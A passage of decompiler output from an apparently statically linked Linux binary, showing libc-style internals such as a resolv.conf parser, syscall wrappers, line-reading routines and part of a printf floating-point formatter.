      if ((lVar4 == 0) && ((*pbVar2 & 0x10) == 0)) {
        do {
          iVar1 = FUN_00402ef7(pbVar2);
          if (iVar1 == 10) break;
        } while (iVar1 != -1);
      }
      else {
        iVar1 = FUN_004053c0(local_238,"options",7);
        if ((iVar1 == 0) && (((int)local_231[0] - 9U < 5 || (local_231[0] == ' ')))) {
          lVar4 = FUN_00405810(local_238,"ndots:");
          if (((lVar4 != 0) && ((int)*(char *)(lVar4 + 6) - 0x30U < 10)) &&
             (uVar5 = FUN_00405083((char *)(lVar4 + 6),&local_328,10),
             (char *)(lVar4 + 6) != local_328)) {
            if (0xf < uVar5) {
              uVar5 = 0xf;
            }
            *(int *)(param_1 + 0x5c) = (int)uVar5;
          }
          lVar4 = FUN_00405810(local_238,"attempts:");
          if (((lVar4 != 0) && ((int)*(char *)(lVar4 + 6) - 0x30U < 10)) &&
             (uVar5 = FUN_00405083((char *)(lVar4 + 6),&local_328,10),
             (char *)(lVar4 + 6) != local_328)) {
            if (10 < uVar5) {
              uVar5 = 10;
            }
            *(int *)(param_1 + 0x58) = (int)uVar5;
          }
          lVar4 = FUN_00405810(local_238,"timeout:");
          if (((lVar4 != 0) &&
              (((byte)(*(char *)(lVar4 + 8) - 0x30U) < 10 || (*(char *)(lVar4 + 8) == '.')))) &&
             (uVar5 = FUN_00405083((char *)(lVar4 + 8),&local_328,10),
             (char *)(lVar4 + 8) != local_328)) {
            if (0x3c < uVar5) {
              uVar5 = 0x3c;
            }
            *(int *)(param_1 + 0x60) = (int)uVar5;
          }
        }
        else {
          iVar1 = FUN_004053c0(local_238,"nameserver",10);
          if ((iVar1 == 0) && (((int)local_231[3] - 9U < 5 || (local_231[3] == ' ')))) {
            pcVar7 = local_22d;
            if (iVar6 < 3) {
              for (; ((int)*pcVar7 - 9U < 5 || (local_328 = pcVar7, *pcVar7 == ' '));
                  pcVar7 = pcVar7 + 1) {
              }
              for (; (((int)*local_328 & 0xdfU) != 0 && (4 < (int)*local_328 - 9U));
                  local_328 = local_328 + 1) {
              }
              *local_328 = '\0';
              iVar1 = FUN_004081be((long)iVar6 * 0x1c + param_1,pcVar7,0);
              iVar6 = iVar6 + (uint)(0 < iVar1);
            }
          }
          else if (((param_2 != (undefined1 *)0x0) &&
                   ((iVar1 = FUN_004053c0(local_238,"domain",6), iVar1 == 0 ||
                    (iVar1 = FUN_004053c0(local_238,"search",6), iVar1 == 0)))) &&
                  (((int)local_232 - 9U < 5 || (local_232 == ' ')))) {
            for (pcVar7 = local_231; ((int)*pcVar7 - 9U < 5 || (*pcVar7 == ' '));
                pcVar7 = pcVar7 + 1) {
            }
            uVar5 = FUN_00405330(pcVar7);
            if (uVar5 < param_3) {
              FUN_00405953(param_2,pcVar7,uVar5 + 1);
            }
          }
        }
      }
      goto LAB_004026bf;
    }
    FUN_00402c18(pbVar2);
    if (iVar6 != 0) goto LAB_00402972;
  }
  FUN_004081be(param_1,"127.0.0.1",0);
  iVar6 = 1;
LAB_00402972:
  *(int *)(param_1 + 0x54) = iVar6;
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00402989 @ 00402989
// ---------------------------------------------------------

void FUN_00402989(void)

{
  FUN_00402994();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402994 @ 00402994
// ---------------------------------------------------------

void FUN_00402994(int param_1,undefined8 param_2,undefined8 param_3,int param_4,undefined8 param_5,
                 undefined4 param_6)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00405a49(0x2c,(long)param_1,param_2,param_3,(long)param_4,param_5,param_6);
  FUN_00400d00(uVar1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_004029c5 @ 004029c5
// ---------------------------------------------------------

void FUN_004029c5(undefined8 param_1,int param_2,int param_3,undefined8 param_4,undefined4 param_5)

{
  syscall();
  FUN_00400d00(0x36,(long)param_2,(long)param_3,param_4,param_5,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_004029ec @ 004029ec
// ---------------------------------------------------------

undefined1  [16] FUN_004029ec(undefined8 param_1,uint param_2,int param_3,undefined8 param_4)

{
  uint uVar1;
  int *piVar2;
  ulong uVar3;
  undefined1 auVar4 [16];
  undefined8 uStack_28;
  
  syscall();
  uVar1 = FUN_00400d00(0x29,(long)(int)param_2,(long)param_3,param_4,0,0);
  uVar3 = (ulong)uVar1;
  if (((int)uVar1 < 0) &&
     (((piVar2 = (int *)FUN_00400b9f(), *piVar2 == 0x16 ||
       (piVar2 = (int *)FUN_00400b9f(), *piVar2 == 0x5d)) && (((long)(int)param_2 & 0x80800U) != 0))
     )) {
    syscall();
    uVar1 = FUN_00400d00(0x29,(long)(int)(param_2 & 0xfff7f7ff),(long)param_3,param_4,0,0);
    uVar3 = (ulong)uVar1;
    if (-1 < (int)uVar1) {
      if ((param_2 >> 0x13 & 1) != 0) {
        syscall();
      }
      if ((param_2 >> 0xb & 1) != 0) {
        syscall();
      }
    }
  }
  auVar4._8_8_ = uStack_28;
  auVar4._0_8_ = uVar3;
  return auVar4;
}


// ---------------------------------------------------------
// Function: FUN_00402abd @ 00402abd
// ---------------------------------------------------------

void FUN_00402abd(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402abe @ 00402abe
// ---------------------------------------------------------

int FUN_00402abe(void)

{
  long lVar1;
  int iVar2;
  long *in_FS_OFFSET;
  undefined1 auStack_88 [128];
  
  FUN_00402abd(0xffffffff);
  FUN_00402bd0(auStack_88);
  syscall();
  iVar2 = FUN_00400d00(0x39);
  if (iVar2 == 0) {
    lVar1 = *in_FS_OFFSET;
    syscall();
    *(undefined8 *)(lVar1 + 0xb8) = 0;
    *(undefined4 *)(lVar1 + 0x38) = 0xba;
    *(undefined8 *)(lVar1 + 0xb0) = 0;
    DAT_0060bf4c = 0;
  }
  FUN_00402c00(auStack_88);
  FUN_00402abd(iVar2 == 0);
  return iVar2;
}


// ---------------------------------------------------------
// Function: FUN_00402b39 @ 00402b39
// ---------------------------------------------------------

void FUN_00402b39(undefined8 param_1)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00405a49(0x3d,0xffffffffffffffff,param_1,0,0,0,0);
  FUN_00400d00(uVar1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402b75 @ 00402b75
// ---------------------------------------------------------

void FUN_00402b75(undefined8 param_1,undefined8 param_2,int param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00405a49(7,param_1,param_2,(long)param_3,0,0,0);
  FUN_00400d00(uVar1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402ba1 @ 00402ba1
// ---------------------------------------------------------

void FUN_00402ba1(int param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00405a49(0x17,(long)param_1,param_2,param_3,param_4,param_5,0);
  FUN_00400d00(uVar1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402bd0 @ 00402bd0
// ---------------------------------------------------------

undefined1  [16] FUN_00402bd0(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}


// ---------------------------------------------------------
// Function: FUN_00402c00 @ 00402c00
// ---------------------------------------------------------

undefined1  [16] FUN_00402c00(void)

{
  syscall();
  return ZEXT816(0xe);
}


// ---------------------------------------------------------
// Function: FUN_00402c18 @ 00402c18
// ---------------------------------------------------------

void FUN_00402c18(long param_1)

{
                    /* WARNING: Could not recover jumptable at 0x00402c18. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (**(code **)(param_1 + 0x18))();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402c1b @ 00402c1b
// ---------------------------------------------------------

undefined4 * FUN_00402c1b(undefined8 param_1,undefined4 *param_2,long param_3,long param_4)

{
  int iVar1;
  
  FUN_00405985(param_2,0,0xe8);
  syscall();
  iVar1 = FUN_00400d00(2,0x80000);
  param_2[0x1e] = iVar1;
  if (iVar1 < 0) {
    param_2 = (undefined4 *)0x0;
  }
  else {
    syscall();
    *param_2 = 9;
    *(long *)(param_2 + 0x16) = param_3 + 8;
    *(long *)(param_2 + 0x18) = param_4 + -8;
    *(code **)(param_2 + 0x10) = FUN_00402cdd;
    *(undefined1 **)(param_2 + 0x14) = &LAB_00402d86;
    *(code **)(param_2 + 6) = FUN_00402cbd;
    param_2[0x23] = 0xffffffff;
  }
  return param_2;
}


// ---------------------------------------------------------
// Function: FUN_00402cba @ 00402cba
// ---------------------------------------------------------

undefined4 FUN_00402cba(undefined4 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00402cbd @ 00402cbd
// ---------------------------------------------------------

void FUN_00402cbd(long param_1)

{
  FUN_00402cba(*(undefined4 *)(param_1 + 0x78));
  syscall();
  FUN_00400d00(3);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402cdd @ 00402cdd
// ---------------------------------------------------------

ulong FUN_00402cdd(uint *param_1,long param_2,ulong param_3)

{
  undefined1 *puVar1;
  ulong uVar2;
  long local_38;
  ulong local_30;
  undefined8 local_28;
  long local_20;
  
  local_20 = *(long *)(param_1 + 0x18);
  local_30 = param_3 - (local_20 != 0);
  local_28 = *(undefined8 *)(param_1 + 0x16);
  syscall();
  local_38 = param_2;
  uVar2 = FUN_00400d00(0x13,&local_38,2);
  if ((long)uVar2 < 1) {
    *param_1 = *param_1 | (uint)uVar2 & 0x30 ^ 0x10;
  }
  else if (local_30 < uVar2) {
    puVar1 = *(undefined1 **)(param_1 + 0x16);
    *(undefined1 **)(param_1 + 2) = puVar1;
    *(undefined1 **)(param_1 + 4) = puVar1 + (uVar2 - local_30);
    uVar2 = param_3;
    if (*(long *)(param_1 + 0x18) != 0) {
      *(undefined1 **)(param_1 + 2) = puVar1 + 1;
      *(undefined1 *)(param_2 + -1 + param_3) = *puVar1;
    }
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_00402d9c @ 00402d9c
// ---------------------------------------------------------

char * FUN_00402d9c(char *param_1,int param_2,byte *param_3)

{
  int iVar1;
  uint uVar2;
  long lVar3;
  byte *pbVar4;
  ulong uVar5;
  char *pcVar6;
  char *pcVar7;
  char *pcVar8;
  int iVar9;
  ulong uVar10;
  
  iVar1 = 0;
  if (-1 < *(int *)(param_3 + 0x8c)) {
    iVar1 = FUN_00408338(param_3);
  }
  iVar9 = param_2 + -1;
  pcVar7 = param_1;
  pcVar8 = param_1;
  if (param_2 < 2) {
    param_3[0x8a] = param_3[0x8a] - 1 | param_3[0x8a];
    if (iVar1 != 0) {
      FUN_0040838c(param_3);
    }
    pcVar8 = (char *)0x0;
    if (iVar9 == 0) {
      *param_1 = '\0';
      pcVar8 = param_1;
    }
  }
  else {
    do {
      if (iVar9 == 0) break;
      lVar3 = FUN_004050b0(*(long *)(param_3 + 8),10,
                           *(long *)(param_3 + 0x10) - *(long *)(param_3 + 8));
      if (lVar3 == 0) {
        uVar5 = *(long *)(param_3 + 0x10) - *(long *)(param_3 + 8);
      }
      else {
        uVar5 = (lVar3 - *(long *)(param_3 + 8)) + 1;
      }
      uVar10 = (long)iVar9;
      if (uVar5 < (ulong)(long)iVar9) {
        uVar10 = uVar5;
      }
      pcVar6 = pcVar7 + uVar10;
      iVar9 = iVar9 - (int)uVar10;
      FUN_00405953(pcVar7,*(undefined8 *)(param_3 + 8),uVar10);
      pbVar4 = (byte *)(uVar10 + *(long *)(param_3 + 8));
      *(byte **)(param_3 + 8) = pbVar4;
      pcVar7 = pcVar6;
      if ((lVar3 != 0) || (iVar9 == 0)) break;
      if (pbVar4 < *(byte **)(param_3 + 0x10)) {
        *(byte **)(param_3 + 8) = pbVar4 + 1;
        uVar2 = (uint)*pbVar4;
      }
      else {
        uVar2 = FUN_004085b3(param_3);
        if ((int)uVar2 < 0) {
          if ((param_1 == pcVar6) || ((*param_3 & 0x10) == 0)) {
            pcVar8 = (char *)0x0;
            goto LAB_00402ed5;
          }
          break;
        }
      }
      pcVar7 = pcVar6 + 1;
      iVar9 = iVar9 + -1;
      *pcVar6 = (char)uVar2;
    } while ((char)uVar2 != '\n');
    if (param_1 != (char *)0x0) {
      *pcVar7 = '\0';
    }
LAB_00402ed5:
    if (iVar1 != 0) {
      FUN_0040838c(param_3);
    }
  }
  return pcVar8;
}


// ---------------------------------------------------------
// Function: FUN_00402ef7 @ 00402ef7
// ---------------------------------------------------------

ulong FUN_00402ef7(long param_1)

{
  byte *pbVar1;
  int iVar2;
  uint uVar3;
  ulong uVar4;
  
  if ((-1 < *(int *)(param_1 + 0x8c)) && (iVar2 = FUN_00408338(), iVar2 != 0)) {
    pbVar1 = *(byte **)(param_1 + 8);
    if (pbVar1 < *(byte **)(param_1 + 0x10)) {
      *(byte **)(param_1 + 8) = pbVar1 + 1;
      uVar3 = (uint)*pbVar1;
    }
    else {
      uVar3 = FUN_004085b3(param_1);
    }
    FUN_0040838c(param_1);
    return (ulong)uVar3;
  }
  pbVar1 = *(byte **)(param_1 + 8);
  if (pbVar1 < *(byte **)(param_1 + 0x10)) {
    *(byte **)(param_1 + 8) = pbVar1 + 1;
    return (ulong)*pbVar1;
  }
  uVar4 = FUN_004085b3(param_1);
  return uVar4;
}


// ---------------------------------------------------------
// Function: FUN_00402f6d @ 00402f6d
// ---------------------------------------------------------

undefined8 FUN_00402f6d(char *param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uStack_28;
  
  puVar1 = PTR_DAT_00409850;
  puVar3 = (undefined4 *)FUN_00400b9f();
  uVar4 = FUN_00405e36(*puVar3);
  if (*(int *)(puVar1 + 0x8c) < 0) {
    iVar2 = 0;
    if (param_1 == (char *)0x0) {
      uVar5 = FUN_00405330(uVar4);
      FUN_00408760(uVar4,uVar5,1,puVar1);
      uVar4 = FUN_004085e9(10,puVar1,uStack_28);
      return uVar4;
    }
  }
  else {
    iVar2 = FUN_00408338(puVar1);
    if (param_1 == (char *)0x0) goto LAB_00402fe9;
  }
  if (*param_1 != '\0') {
    uVar5 = FUN_00405330(param_1);
    FUN_00408760(param_1,uVar5,1,puVar1);
    FUN_004085e9(0x3a,puVar1);
    FUN_004085e9(0x20,puVar1);
  }
LAB_00402fe9:
  uVar5 = FUN_00405330(uVar4);
  FUN_00408760(uVar4,uVar5,1,puVar1);
  FUN_004085e9(10,puVar1);
  if (iVar2 != 0) {
    uVar4 = FUN_0040838c(puVar1);
    return uVar4;
  }
  return uStack_28;
}


// ---------------------------------------------------------
// Function: FUN_00403064 @ 00403064
// ---------------------------------------------------------

void FUN_00403064(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8,
                 undefined8 param_9,undefined8 param_10,undefined8 param_11,undefined8 param_12,
                 undefined8 param_13,undefined8 param_14)

{
  char in_AL;
  undefined4 local_d0;
  undefined4 local_cc;
  undefined1 *local_c8;
  undefined1 *local_c0;
  undefined1 local_b8 [8];
  undefined8 local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = param_1;
    local_78 = param_2;
    local_68 = param_3;
    local_58 = param_4;
    local_48 = param_5;
    local_38 = param_6;
    local_28 = param_7;
    local_18 = param_8;
  }
  local_c8 = &stack0x00000008;
  local_c0 = local_b8;
  local_d0 = 8;
  local_cc = 0x30;
  local_b0 = param_10;
  local_a8 = param_11;
  local_a0 = param_12;
  local_98 = param_13;
  local_90 = param_14;
  FUN_004048aa(PTR_DAT_00409858,param_9,&local_d0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00403102 @ 00403102
// ---------------------------------------------------------

int FUN_00403102(undefined8 param_1)

{
  undefined1 *puVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  
  puVar2 = PTR_DAT_00409858;
  iVar3 = 0;
  if (-1 < *(int *)(PTR_DAT_00409858 + 0x8c)) {
    iVar3 = FUN_00408338(PTR_DAT_00409858);
  }
  iVar4 = FUN_00408680(param_1,puVar2);
  uVar5 = 1;
  if (-1 < iVar4) {
    if ((puVar2[0x8b] == '\n') ||
       (puVar1 = *(undefined1 **)(puVar2 + 0x28), *(undefined1 **)(puVar2 + 0x20) <= puVar1)) {
      uVar5 = FUN_004083d1(puVar2,10);
      uVar5 = uVar5 >> 0x1f;
    }
    else {
      *(undefined1 **)(puVar2 + 0x28) = puVar1 + 1;
      *puVar1 = 10;
      uVar5 = 0;
    }
  }
  if (iVar3 != 0) {
    FUN_0040838c(puVar2);
  }
  return -uVar5;
}


// ---------------------------------------------------------
// Function: FUN_00403187 @ 00403187
// ---------------------------------------------------------

void FUN_00403187(longdouble *param_1,uint param_2,uint *param_3)

{
  uint uVar1;
  int *piVar2;
  uint *puVar3;
  ulong *puVar4;
  short *psVar5;
  ushort *puVar6;
  char *pcVar7;
  ulong uVar8;
  byte *pbVar9;
  double *pdVar10;
  longdouble *plVar11;
  
  if (0x16 < param_2) {
    return;
  }
  switch(param_2) {
  case 9:
  case 0xc:
  case 0xd:
  case 0xe:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar4 = (ulong *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar4 = *(ulong **)(param_3 + 2);
      *(ulong **)(param_3 + 2) = puVar4 + 1;
    }
    uVar8 = *puVar4;
    break;
  case 10:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      piVar2 = (int *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      piVar2 = *(int **)(param_3 + 2);
      *(int **)(param_3 + 2) = piVar2 + 2;
    }
    uVar8 = (ulong)*piVar2;
    break;
  case 0xb:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar3 = (uint *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar3 = *(uint **)(param_3 + 2);
      *(uint **)(param_3 + 2) = puVar3 + 2;
    }
    uVar8 = (ulong)*puVar3;
    break;
  case 0xf:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      psVar5 = (short *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      psVar5 = *(short **)(param_3 + 2);
      *(short **)(param_3 + 2) = psVar5 + 4;
    }
    uVar8 = (ulong)*psVar5;
    break;
  case 0x10:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar6 = (ushort *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar6 = *(ushort **)(param_3 + 2);
      *(ushort **)(param_3 + 2) = puVar6 + 4;
    }
    uVar8 = (ulong)*puVar6;
    break;
  case 0x11:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      pcVar7 = (char *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      pcVar7 = *(char **)(param_3 + 2);
      *(char **)(param_3 + 2) = pcVar7 + 8;
    }
    uVar8 = (ulong)*pcVar7;
    break;
  case 0x12:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      pbVar9 = (byte *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      pbVar9 = *(byte **)(param_3 + 2);
      *(byte **)(param_3 + 2) = pbVar9 + 8;
    }
    uVar8 = (ulong)*pbVar9;
    break;
  case 0x13:
    uVar1 = param_3[1];
    if (uVar1 < 0xb0) {
      pdVar10 = (double *)((ulong)uVar1 + *(long *)(param_3 + 4));
      param_3[1] = uVar1 + 0x10;
    }
    else {
      pdVar10 = *(double **)(param_3 + 2);
      *(double **)(param_3 + 2) = pdVar10 + 1;
    }
    *param_1 = (longdouble)*pdVar10;
    return;
  case 0x14:
    plVar11 = (longdouble *)(*(long *)(param_3 + 2) + 0xfU & 0xfffffffffffffff0);
    *(longdouble **)(param_3 + 2) = plVar11 + 1;
    *param_1 = *plVar11;
  default:
    return;
  }
  *(ulong *)param_1 = uVar8;
  return;
}


// ---------------------------------------------------------
// Function: FUN_004032f5 @ 004032f5
// ---------------------------------------------------------

void FUN_004032f5(byte *param_1,undefined8 param_2,undefined8 param_3)

{
  if ((*param_1 & 0x20) == 0) {
    FUN_004086b5(param_2,param_3,param_1);
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0040330c @ 0040330c
// ---------------------------------------------------------

void FUN_0040330c(undefined8 param_1,char param_2,int param_3,int param_4,uint param_5)

{
  uint uVar1;
  uint uVar2;
  undefined1 auStack_118 [256];
  
  if (((param_5 & 0x12000) == 0) && (param_4 < param_3)) {
    uVar1 = param_3 - param_4;
    uVar2 = 0x100;
    if (uVar1 < 0x101) {
      uVar2 = uVar1;
    }
    FUN_00405985(auStack_118,(int)param_2,uVar2);
    for (uVar2 = uVar1; 0xff < uVar2; uVar2 = uVar2 - 0x100) {
      FUN_004032f5(param_1,auStack_118,0x100);
    }
    FUN_004032f5(param_1,auStack_118,uVar1 & 0xff);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00403384 @ 00403384
// ---------------------------------------------------------

char * FUN_00403384(ulong param_1,char *param_2)

{
  undefined1 auVar1 [16];
  
  for (; param_1 != 0; param_1 = param_1 / 10) {
    param_2 = param_2 + -1;
    auVar1._8_8_ = 0;
    auVar1._0_8_ = param_1;
    *param_2 = SUB161(auVar1 % ZEXT816(10),0) + '0';
  }
  return param_2;
}


// ---------------------------------------------------------
// Function: FUN_004033a4 @ 004033a4
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

int FUN_004033a4(undefined8 param_1,int param_2,ulong param_3,uint param_4,uint param_5,
                undefined8 param_6,longdouble param_7)

{
  undefined1 auVar1 [16];
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  char *pcVar6;
  byte *pbVar7;
  ulong uVar8;
  ulong uVar9;
  undefined1 *puVar10;
  byte *pbVar11;
  byte bVar12;
  uint *puVar13;
  uint *puVar14;
  uint uVar15;
  undefined8 extraout_RDX;
  undefined *puVar16;
  uint uVar17;
  uint uVar18;
  ulong uVar19;
  ulong uVar20;
  uint uVar21;
  long lVar22;
  uint uVar23;
  uint *puVar24;
  uint *puVar25;
  uint *puVar26;
  byte *pbVar27;
  bool bVar28;
  longdouble in_ST0;
  longdouble lVar29;
  longdouble lVar30;
  longdouble lVar31;
  undefined8 local_1d88;
  undefined2 uStack_1d80;
  undefined6 uStack_1d7e;
  undefined1 *local_1d48;
  char *local_1d38;
  uint local_1d10 [4];
  byte local_1cfe;
  byte local_1cfd [8];
  byte local_1cf5;
  byte local_1cf4 [16];
  uint local_1ce4 [1770];
  uint local_13c [67];
  
  uVar19 = param_3 & 0xffffffff;
  local_1d10[0] = 0;
  local_1d88 = SUB108(param_7,0);
  uVar2 = local_1d88;
  iVar3 = FUN_00407cc8();
  if (iVar3 == 0) {
    if ((param_4 >> 0xb & 1) == 0) {
      bVar28 = (param_4 & 1) != 0;
      local_1d38 = " 0X-0x+0x 0x";
      uVar23 = (uint)bVar28;
      if (!bVar28) {
        local_1d38 = "0X+0X 0X-0x+0x 0x";
      }
    }
    else {
      uVar23 = 1;
      local_1d38 = "+0X 0X-0x+0x 0x";
    }
  }
  else {
    uVar23 = 1;
    local_1d38 = "-0X+0X 0X-0x+0x 0x";
    param_7 = -param_7;
  }
  local_1d88 = SUB108(param_7,0);
  uStack_1d80 = (undefined2)((unkuint10)param_7 >> 0x40);
  iVar3 = FUN_00407c7c(uVar2);
  if (iVar3 < 2) {
    puVar16 = &DAT_00409ab7;
    if ((param_5 & 0x20) != 0) {
      puVar16 = &DAT_00409ab3;
    }
    if ((NAN(param_7)) && (puVar16 = &DAT_00409abb, (param_5 & 0x20) != 0)) {
      puVar16 = &DAT_00409abf;
    }
    iVar3 = uVar23 + 3;
    FUN_0040330c(param_1,0x20,param_2,iVar3,param_4 & 0xfffeffff);
    FUN_004032f5(param_1,local_1d38,uVar23);
    FUN_004032f5(param_1,puVar16,3);
    FUN_0040330c(param_1,0x20,param_2,iVar3,param_4 ^ 0x2000);
    if (param_2 <= iVar3) {
      return iVar3;
    }
    return param_2;
  }
  FUN_00407cdc(local_1d10,CONCAT62(uStack_1d7e,uStack_1d80),extraout_RDX,local_1d88);
  in_ST0 = in_ST0 + in_ST0;
  lVar31 = (longdouble)0;
  if (in_ST0 != lVar31) {
    local_1d10[0] = local_1d10[0] - 1;
  }
  uVar21 = param_5 | 0x20;
  uVar17 = (uint)param_3;
  if (uVar21 == 0x61) {
    lVar29 = (longdouble)_DAT_00409ce8;
    pcVar6 = local_1d38 + 9;
    if ((param_5 & 0x20) == 0) {
      pcVar6 = local_1d38;
    }
    iVar3 = uVar23 + 2;
    if (uVar17 < 0xf) {
      lVar30 = (longdouble)_DAT_00409cd8;
      iVar4 = 0xf - uVar17;
      while (iVar4 = iVar4 + -1, iVar4 != -1) {
        lVar30 = lVar30 * lVar29;
      }
      if (*pcVar6 == '-') {
        in_ST0 = -((-in_ST0 - lVar30) + lVar30);
      }
      else {
        in_ST0 = (in_ST0 + lVar30) - lVar30;
      }
    }
    pbVar11 = local_1cfd;
    pbVar7 = (byte *)FUN_00403384((long)(int)((local_1d10[0] ^ (int)local_1d10[0] >> 0x1f) -
                                             ((int)local_1d10[0] >> 0x1f)),pbVar11,
                                  CONCAT62(uStack_1d7e,uStack_1d80));
    if (pbVar7 == pbVar11) {
      pbVar7 = &local_1cfe;
      local_1cfe = 0x30;
    }
    pbVar7[-1] = ((byte)((int)local_1d10[0] >> 0x1f) & 2) + 0x2b;
    pbVar7[-2] = (byte)param_5 + 0xf;
    pbVar11 = local_1cfd;
    do {
      *pbVar11 = (byte)param_5 & 0x20 | "0123456789ABCDEF-0X+0X 0X-0x+0x 0x"[(int)ROUND(in_ST0)];
      in_ST0 = (in_ST0 - (longdouble)(int)ROUND(in_ST0)) * lVar29;
      pbVar27 = pbVar11 + 1;
      if ((pbVar11 == local_1cfd) &&
         (((in_ST0 != lVar31 || (0 < (int)uVar17)) || ((param_4 & 8) != 0)))) {
        pbVar11[1] = 0x2e;
        pbVar27 = pbVar11 + 2;
      }
      pbVar11 = pbVar27;
    } while (in_ST0 != lVar31);
    pbVar27 = local_1cfd + -(long)(pbVar7 + -2);
    if ((long)(int)uVar17 <= (0x7ffffffd - (long)pbVar27) - (long)iVar3) {
      if ((uVar17 == 0) ||
         (iVar4 = uVar17 + 2, (long)(int)uVar17 < (long)(pbVar11 + (-1 - (long)local_1cfd)))) {
        iVar4 = (int)pbVar11 - (int)local_1cfd;
      }
      iVar4 = iVar4 + (int)pbVar27;
      iVar5 = iVar4 + iVar3;
      FUN_0040330c(param_1,0x20,param_2,iVar5,param_4);
      FUN_004032f5(param_1,pcVar6,iVar3);
      FUN_0040330c(param_1,0x30,param_2,iVar5,param_4 ^ 0x10000);
      lVar22 = (long)pbVar11 - (long)local_1cfd;
      FUN_004032f5(param_1,local_1cfd,lVar22);
      FUN_0040330c(param_1,0x30,(iVar4 - (int)pbVar27) - (int)lVar22,0,0);
      FUN_004032f5(param_1,pbVar7 + -2,pbVar27);
      FUN_0040330c(param_1,0x20,param_2,iVar5,param_4 ^ 0x2000);
      if (param_2 < iVar5) {
        return iVar5;
      }
      return param_2;
    }
  }
  else {
    if ((int)uVar17 < 0) {
      uVar19 = 6;
    }
    if (in_ST0 != lVar31) {
      in_ST0 = in_ST0 * (longdouble)_DAT_00409cec;
      local_1d10[0] = local_1d10[0] - 0x1c;
    }
    puVar24 = local_1ce4;
    puVar26 = local_1ce4;
    if (-1 < (int)local_1d10[0]) {
      puVar24 = local_13c;
      puVar26 = local_13c;
    }
    do {
      puVar25 = puVar24 + 1;
      *puVar24 = (uint)(long)ROUND(in_ST0);
      in_ST0 = (in_ST0 - (longdouble)((long)ROUND(in_ST0) & 0xffffffff)) * (longdouble)_DAT_00409cf0
      ;
      puVar24 = puVar25;
    } while (in_ST0 != lVar31);
    bVar28 = false;
    puVar24 = puVar26;
    for (uVar17 = local_1d10[0]; 0 < (int)uVar17; uVar17 = uVar17 - uVar18) {
      uVar18 = 0x1d;
      if ((int)uVar17 < 0x1e) {
        uVar18 = uVar17;
      }
      uVar8 = 0;
      puVar13 = puVar25;
      while( true ) {
        puVar13 = puVar13 + -1;
        if (puVar13 < puVar24) break;
        uVar8 = (uVar8 & 0xffffffff) + ((ulong)*puVar13 << ((byte)uVar18 & 0x3f));
        auVar1._8_8_ = 0;
        auVar1._0_8_ = uVar8;
        uVar8 = uVar8 / 1000000000;
        *puVar13 = SUB164(auVar1 % ZEXT816(1000000000),0);
      }
      if ((uint)uVar8 != 0) {
        puVar24[-1] = (uint)uVar8;
        puVar24 = puVar24 + -1;
      }
      for (; (puVar24 < puVar25 && (puVar25[-1] == 0)); puVar25 = puVar25 + -1) {
      }
      bVar28 = true;
    }
    if (bVar28) {
      local_1d10[0] = uVar17;
    }
    iVar3 = (int)uVar19;
    uVar8 = 0;
    uVar20 = (ulong)((iVar3 + 0x1dU) / 9 + 1);
    for (uVar17 = local_1d10[0]; (int)uVar17 < 0; uVar17 = uVar17 + iVar4) {
      iVar4 = -uVar17;
      if ((int)uVar17 < -9) {
        iVar4 = 9;
      }
      bVar12 = (byte)iVar4;
      uVar18 = 0;
